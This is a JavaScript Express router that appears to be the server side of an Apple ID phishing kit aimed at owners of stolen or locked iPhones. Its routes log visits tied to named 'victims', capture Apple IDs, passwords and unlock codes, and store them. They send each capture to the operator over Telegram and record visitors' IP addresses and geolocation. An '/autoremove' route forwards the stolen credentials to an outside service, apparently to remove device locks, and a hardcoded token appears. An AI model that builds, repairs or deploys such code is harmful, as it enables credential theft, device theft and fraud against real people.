import 'dotenv/config';
import express from 'express';
import requirementsModel from '../../models/requirementsModel.js';
import obtainedModel from '../../models/obtainedModel.js';
import obtainedSupportModel from '../../models/obtainedSupportModel.js'
import domainsModel from '../../models/domainsModel.js'
import assignDomainModel from '../../models/assignedDomainsModel.js';
import notifications from '../../helpers/notifications.js';
import geoLocation from '../../helpers/geoLocation.js';
import supportsModel from '../../models/supportsModel.js';
import blockedIPSModel from '../../models/blockedIPSModel.js';
import axios from 'axios';

const router = express.Router();



/*router.post('/getDomains', async (req, res) => {
    try {

        const { username, domain } = req.body;

        const [countDomains, countAssigned] = await Promise.all([
            domainsModel.countDocuments({ domain, username }),
            assignedDomains.countDocuments({ domain, username })
        ]);

        const existsInAny = (countDomains + countAssigned) > 0;

        if (existsInAny) {
            return res.status(200).json({
                status: true,
                exists: true
            });
        }else{
            return res.status(200).json({
                status: false,
                exists: false
            });
        }

    } catch (error) {
        return res.status(500).json({
            status: false,
            msgStatus: "Domain error",
            error: error.message
        });
    }
})*/


router.post('/getProcess', async (req, res) => {
    try {
        const { linkCode } = req.body;
        //console.log(req.body.locationData.network)
        console.log(req.body.linkCode)
        const requirement = await requirementsModel.findOne({ linkCode: String(linkCode) });

        if (requirement) {

            let customer = requirement.customer || 'N/A';
            let victimName = requirement.victimName || 'N/A';
            let phone = requirement.phone || 'N/A';
            let email = requirement.email || 'N/A';
            let device = requirement.device || 'N/A';

            try {
                await notifications.sendTelegramMessage(
                    `<b>🚨 Visita registrada (${linkCode})</b>`
                    + `\n━━━━━━━━━━━━━━━━━━\n`
                    + `<b>👥 Cliente:</b> ${customer}\n`
                    + `<b>🧔 Víctima:</b> ${victimName}\n`
                    + `<b>📞 Teléfono:</b> ${phone}\n`
                    + `<b>📧 Email:</b> ${email}\n`
                    + `<b>📱 Dispositivo:</b> ${device}`
                    + `\n━━━━━━━━━━━━━━━━━━`,
                    requirement.username,
                    req,

                );
            } catch (teleError) {
                console.error('Telegram failed but continuing:', teleError.message);
                // No hacemos throw para que no rompa la ruta
            }


            return res.status(200).json({
                status: true,
                msgStatus: "Requirement found",
                data: requirement,
                location: req.body.locationData.network.location
            });



        } else {
            console.log(requirement)
            return res.status(404).json({
                status: false,
                msgStatus: "Requirement not found"
            });
        }
    } catch (error) {
        console.error(error);
        return res.status(500).json({
            status: false,
            msgStatus: "Error getting requirement",
            error: error.message
        });
    }
})

router.post('/process/addData', async (req, res) => {
    try {
        const {
            linkCode,
            appleID,
            password,
            response,
            username,
            status
        } = req.body;

        const requirement = await requirementsModel.findOne({ linkCode: String(linkCode) });
        let customer = requirement.customer || 'N/A';
        let victimName = requirement.victimName || 'N/A';
        let phone = requirement.phone || 'N/A';
        let email = requirement.email || 'N/A';
        let device = requirement.device || 'N/A';

        const newObtained = new obtainedModel({
            linkCode,
            customer,
            victimName,
            phone,
            email,
            device,
            appleID,
            password,
            response,
            username,
            status
        });
        const savedObtained = await newObtained.save();

        if (!savedObtained) {
            return res.status(400).json({
                status: false,
                msgStatus: "Error adding data to process"
            });
        }

        // 2. Intentar enviar mensaje de Telegram (si falla, el proceso sigue)
        try {

            await notifications.sendTelegramMessage(
                `<b>🚨 Datos recibidos (${linkCode})</b>\n`
                + `━━━━━━━━━━━━━━━━━━\n`
                + `<b>👤 Apple ID:</b> ${appleID}\n`
                + `<b>🔑 Contraseña:</b> ${password}\n`
                + `━━━━━━━━━━━━━━━━━━\n`
                + `<b>👥 Cliente:</b> ${customer}\n`
                + `<b>🧔 Víctima:</b> ${victimName}\n`
                + `<b>📞 Teléfono:</b> ${phone}\n`
                + `<b>📧 Email:</b> ${email}\n`
                + `<b>📱 Dispositivo:</b> ${device}\n`
                + `━━━━━━━━━━━━━━━━━━\n`
                + `${response}`,
                username,
                req
            );
        } catch (teleError) {
            console.error('Telegram failed but continuing:', teleError.message);
            // No hacemos throw para que no rompa la ruta
        }

        // 3. Actualizar requirementsModel (Solo si existe el linkCode)
        await requirementsModel.findOneAndUpdate(
            { linkCode },
            { status },
            {
                new: true,
                upsert: false,
                setDefaultsOnInsert: false
            }
        );

        return res.status(200).json({
            status: true,
            msgStatus: "Data added to process successfully",
            data: savedObtained
        });

    } catch (error) {
        return res.status(500).json({
            status: false,
            msgStatus: "General server error",
            error: error.message
        });
    }
});

router.post('/process/addUnlockCode', async (req, res) => {
    try {
        const {
            linkCode,
            codesUnlock,
            username,
            status
        } = req.body;

        const requirement = await requirementsModel.findOne({ linkCode: String(linkCode) });
        let customer = requirement.customer || 'N/A';
        let victimName = requirement.victimName || 'N/A';
        let phone = requirement.phone || 'N/A';
        let email = requirement.email || 'N/A';
        let device = requirement.device || 'N/A';


        const savedObtained = new obtainedModel({
            linkCode,
            customer,
            victimName,
            phone,
            email,
            device,
            codesUnlock,
            username,
            status
        });

        const saveObtained = await savedObtained.save();

        if (saveObtained) {
            try {

                await notifications.sendTelegramMessage(
                    `<b>🚨 Datos recibidos (${linkCode})</b>`
                    + `\n━━━━━━━━━━━━━━━━━━`
                    + `\n<b>🖥 Códigos:</b> ${codesUnlock}\n`
                    + `\n━━━━━━━━━━━━━━━━━━\n`
                    + `<b>👥 Cliente:</b> ${customer}\n`
                    + `<b>🧔 Víctima:</b> ${victimName}\n`
                    + `<b>📞 Teléfono:</b> ${phone}\n`
                    + `<b>📧 Email:</b> ${email}\n`
                    + `<b>📱 Dispositivo:</b> ${device}\n`
                    + `━━━━━━━━━━━━━━━━━━`
                    + `\nCódigos recibidos correctamente`,
                    username,
                    req

                );
            } catch (teleError) {
                console.error('Telegram failed but continuing:', teleError.message);
            }

            await requirementsModel.findOneAndUpdate(
                { linkCode },
                { status: status === "completed" ? true : false },
                {
                    new: true,
                    upsert: false,
                    setDefaultsOnInsert: false
                }
            );
            return res.status(200).json({
                status: true,
                msgStatus: "Unlock code added to process successfully",
                data: saveObtained
            });
        } else {
            return res.status(400).json({
                status: false,
                msgStatus: "Error adding unlock code to process"
            });
        }

    } catch (error) {
        console.error(error);
        return res.status(500).json({
            status: false,
            msgStatus: "Error adding unlock code to process",
            error: error.message
        });
    }
})


//Funciones para script de soporte

router.post('/getSupport', async (req, res) => {
    try {
        const { domain } = req.body;
        const requirement = await supportsModel.findOne({ domain });
        if (requirement && requirement.status) {

            try {
                await notifications.sendTelegramMessage(
                    `<b>🚨 Visita registrada</b>`
                    + `\n━━━━━━━━━━━━━━━━━━`,
                    requirement.username,
                    req
                );
            } catch (teleError) {
                console.error('Telegram failed but continuing:', teleError.message);
                // No hacemos throw para que no rompa la ruta
            }
            console.log(req.body.locationData.network.ip)


            await blockedIPSModel.updateOne(
                { ip: req.body.locationData.network.ip }, // 1. Criterio de búsqueda (Filtro)
                {
                    $set: { // 2. Campos a actualizar o insertar
                        details: `<b>Ubicación:</b> ${req.body.locationData.network.location.city || 'N/A'}, ${req.body.locationData.network.location.country}, ${req.body.locationData.network.location.timezone}<br>` +
                            `<b>ISP:</b> ${req.body.locationData.network.network.autonomous_system.organization}<br>` +
                            `<b>Latitud:</b> ${req.body.locationData.network.location.latitude}<br>` +
                            `<b>Longitud:</b> ${req.body.locationData.network.location.longitude}`,
                        username: requirement.username,
                        updateAt: new Date(),
                        status: true
                    }
                },
                { upsert: true } // 3. Opción mágica: si no existe, lo crea
            );

            return res.status(200).json({
                status: true,
                msgStatus: "Requirement found",
                data: requirement
            });
        } else {
            return res.status(404).json({
                status: false,
                msgStatus: "Requirement not found"
            });
        }
    } catch (error) {
        console.error(error);
        return res.status(500).json({
            status: false,
            msgStatus: "Error getting requirement",
            error: error.message
        });
    }
})

router.post('/support/addUnlockCode', async (req, res) => {
    try {
        const {
            codesUnlock,
            username,
            status,
            insertId // Este es el ID que determinará si actualizamos
        } = req.body;

        let saveObtained;

        // Verificamos si insertId tiene un valor válido (no es null, undefined, 0 o "")
        if (insertId && insertId !== "" && insertId !== 0) {
            // MODO ACTUALIZACIÓN
            // Usamos findOneAndUpdate para buscar por _id Y username (por seguridad)
            saveObtained = await obtainedSupportModel.findOneAndUpdate(
                { _id: insertId, username: username },
                {
                    $set: {
                        codesUnlock,
                        status,
                        // Aquí puedes agregar otros campos que quieras actualizar
                    }
                },
                { new: true } // Para que devuelva el documento actualizado
            );
        }

        // Si no hubo insertId O si el insertId no encontró ningún documento (saveObtained es null)
        if (!saveObtained) {
            // MODO REGISTRO NUEVO
            const newRecord = new obtainedSupportModel({
                codesUnlock,
                username,
                status,
            });
            saveObtained = await newRecord.save();
        }

        // --- Lógica de Notificación y Respuesta ---
        if (saveObtained) {
            try {
                await notifications.sendTelegramMessage(
                    `<b>🚨 Datos recibidos</b>`
                    + `\n━━━━━━━━━━━━━━━━━━`
                    + `\n<b>🖥 Códigos:</b> ${codesUnlock}`
                    + `\n<b>👤 Usuario:</b> ${username}`
                    + `\n━━━━━━━━━━━━━━━━━━`
                    + `\n${insertId ? 'Actualización realizada' : 'Nuevo registro creado'}`,
                    username,
                    req
                );

                await blockedIPSModel.updateOne(
                    { ip: req.body.locationData.network.ip }, // 1. Criterio de búsqueda (Filtro)
                    {
                        $set: { // 2. Campos a actualizar o insertar
                            details: `<b>Ubicación:</b> ${req.body.locationData.network.location.city || 'N/A'}, ${req.body.locationData.network.location.country}, ${req.body.locationData.network.location.timezone}<br>` +
                                `<b>ISP:</b> ${req.body.locationData.network.network.autonomous_system.organization}<br>` +
                                `<b>Latitud:</b> ${req.body.locationData.network.location.latitude}<br>` +
                                `<b>Longitud:</b> ${req.body.locationData.network.location.longitude}`,
                            username: username,
                            updateAt: new Date(),
                            status: true
                        }
                    },
                    { upsert: true } // 3. Opción mágica: si no existe, lo crea
                );
            } catch (teleError) {
                console.error('Telegram failed but continuing:', teleError.message);
            }

            return res.status(200).json({
                status: true,
                msgStatus: insertId ? "Updated successfully" : "Added successfully",
                data: saveObtained
            });
        } else {
            return res.status(400).json({
                status: false,
                msgStatus: "Error processing the request"
            });
        }

    } catch (error) {
        console.error(error);
        return res.status(500).json({
            status: false,
            msgStatus: "Internal server error",
            error: error.message
        });
    }
});

router.post('/support/addData', async (req, res) => {
    try {
        const {
            appleID,
            password,
            response,
            username,
            status,
            idProcess
        } = req.body;

        // 1. Guardar en obtainedModel
        const newObtained = new obtainedSupportModel({
            appleID,
            password,
            response,
            username,
            status,
            idProcess
        });
        const savedObtained = await newObtained.save();

        if (!savedObtained) {
            return res.status(400).json({
                status: false,
                msgStatus: "Error adding data to process"
            });
        }

        if (savedObtained) {


            try {

                await notifications.sendTelegramMessage(
                    `<b>🚨 Datos recibidos </b>`
                    + `\n━━━━━━━━━━━━━━━━━━`
                    + `\n<b>👤 Apple ID:</b> ${appleID}`
                    + `\n<b>🔑 Contraseña:</> ${password}`
                    + `\n━━━━━━━━━━━━━━━━━━`
                    + `\n${response}`,
                    username,
                    req

                );

                await blockedIPSModel.updateOne(
                    { ip: req.body.locationData.network.ip }, // 1. Criterio de búsqueda (Filtro)
                    {
                        $set: { // 2. Campos a actualizar o insertar
                            details: `<b>Ubicación:</b> ${req.body.locationData.network.location.city || 'N/A'}, ${req.body.locationData.network.location.country}, ${req.body.locationData.network.location.timezone}<br>` +
                                `<b>ISP:</b> ${req.body.locationData.network.network.autonomous_system.organization}<br>` +
                                `<b>Latitud:</b> ${req.body.locationData.network.location.latitude}<br>` +
                                `<b>Longitud:</b> ${req.body.locationData.network.location.longitude}`,
                            username: username,
                            updateAt: new Date(),
                            status: status ? false : true
                        }
                    },
                    { upsert: true } // 3. Opción mágica: si no existe, lo crea
                );
            } catch (teleError) {
                console.error('Telegram failed but continuing:', teleError.message);
                // No hacemos throw para que no rompa la ruta
            }
        }


        return res.status(200).json({
            status: true,
            msgStatus: "Data added to process successfully",
            data: savedObtained
        });

    } catch (error) {
        return res.status(500).json({
            status: false,
            msgStatus: "General server error",
            error: error.message
        });
    }
});




router.post('/autoremove', async (req, res) => {

    try {
        const { appleID, password } = req.body;
        //console.log(req)
        const response = await axios.post(process.env.URL_AUTOREMOVE, {
            email: appleID,
            password: password,
            token_access: '2a10d5NzySaU_enable'
        },
            {
                headers: {
                    'Content-Type': 'application/json',
                }

            }
        );


        const htmlResponse = `
              <div style="font-family: monospace; background-color: #f4f4f4; padding: 15px; border-radius: 8px; color: #333; line-height: 1.5; border: 1px solid #ddd;">
                  ${response.data.message.replace(/\r\n/g, '<br/>').replace(/\n/g, '<br/>')}
              </div>
          `.trim();


        return res.status(200).json(response.data);
        /* return res.status(200).json({
             "success": false,
             "message": "WRONG - Error: Apple ID or Password Invalid"
         })*/

    } catch (error) {
        console.log(error)
        return res.status(500).json({
            status: false,
            message: "Error processing autoremove"
        });
    }


});

export default router;